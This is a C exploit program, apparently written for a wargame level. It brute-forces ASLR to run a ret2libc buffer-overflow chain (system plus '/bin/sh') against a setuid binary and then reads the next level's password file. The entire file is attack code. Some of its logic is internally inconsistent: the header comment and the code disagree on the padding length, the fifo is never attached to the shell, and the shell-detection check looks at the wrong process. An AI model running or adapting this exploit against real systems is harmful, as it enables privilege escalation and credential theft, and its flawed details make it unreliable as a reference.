/* blackbox L3 brute: getowner ret2libc over randomized ASLR bases.
 * Re-execve /home/level2/getowner ~3000x per guessed libc base; the overflow
 * chain = 135 A's + [system][fake-ret][&"/bin/sh"] at buf+140 (no NUL bytes).
 * Hit detector: a child whose /proc/<pid>/comm == "sh" (system() spawned it)
 * => feed `cat /home/level3/password` via fifo, capture to /dev/shm/win.txt.
 * Build: TMPDIR=/dev/shm gcc -o /dev/shm/brute4 /dev/shm/brute4.c (32-bit box).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/wait.h>
#include <fcntl.h>

#define GETOWNER "/home/level2/getowner"
#define LIBC_MIN 0xb75c8000u
#define LIBC_MAX 0xb7674000u
#define PAGE     0x1000u

/* glibc 2.3.6 /lib/tls offsets (measured on-box 2026-11-28):
 *   system   = base + 0x359b0
 *   "/bin/sh"= base + 0x120dce  */
int main(int argc, char **argv) {
    unsigned int base;
    int fd, n;
    char buf[256], cmd[64];
    /* fifo for feeding the spawned shell once we win */
    mkfifo("/dev/shm/bb_fifo", 0666);

    for (base = LIBC_MIN; base <= LIBC_MAX; base += PAGE) {
        int attempt;
        for (attempt = 0; attempt < 3000; attempt++) {
            pid_t pid = fork();
            if (pid == 0) {
                unsigned int chain[3];
                char *env[] = { NULL };
                memset(buf, 'A', 140);
                chain[0] = base + 0x359b0;   /* system   */
                chain[1] = 0xdeadbeef;       /* fake ret */
                chain[2] = base + 0x120dce;  /* "/bin/sh"*/
                memcpy(buf + 140, chain, 12);
                /* argv[1] = the overflow payload (strcpy'd into buf[128]) */
                execl(GETOWNER, "getowner", buf, (char *)NULL);
                _exit(127);
            } else {
                int status;
                /* poll the child's comm: "sh" = system() ran our chain */
                char pcomm[64];
                int hit = 0, k;
                for (k = 0; k < 40; k++) {
                    snprintf(pcomm, sizeof(pcomm), "/proc/%d/comm", pid);
                    if ((fd = open(pcomm, O_RDONLY)) >= 0) {
                        n = read(fd, pcomm, 16);
                        close(fd);
                        if (n >= 2 && strncmp(pcomm, "sh", 2) == 0) { hit = 1; break; }
                    }
                    if (waitpid(pid, &status, WNOHANG) == pid) break;
                    usleep(200);
                }
                if (!hit) { waitpid(pid, &status, 0); continue; }
                /* WIN: feed the shell the password read */
                fd = open("/dev/shm/bb_fifo", O_WRONLY);
                write(fd, "cat /home/level3/password > /dev/shm/win.txt\n", 45);
                write(fd, "exit\n", 5);
                close(fd);
                waitpid(pid, &status, 0);
                printf("HIT base=0x%x\n", base);
                return 0;
            }
        }
        fprintf(stderr, "base 0x%x swept\n", base);
    }
    return 1;
}
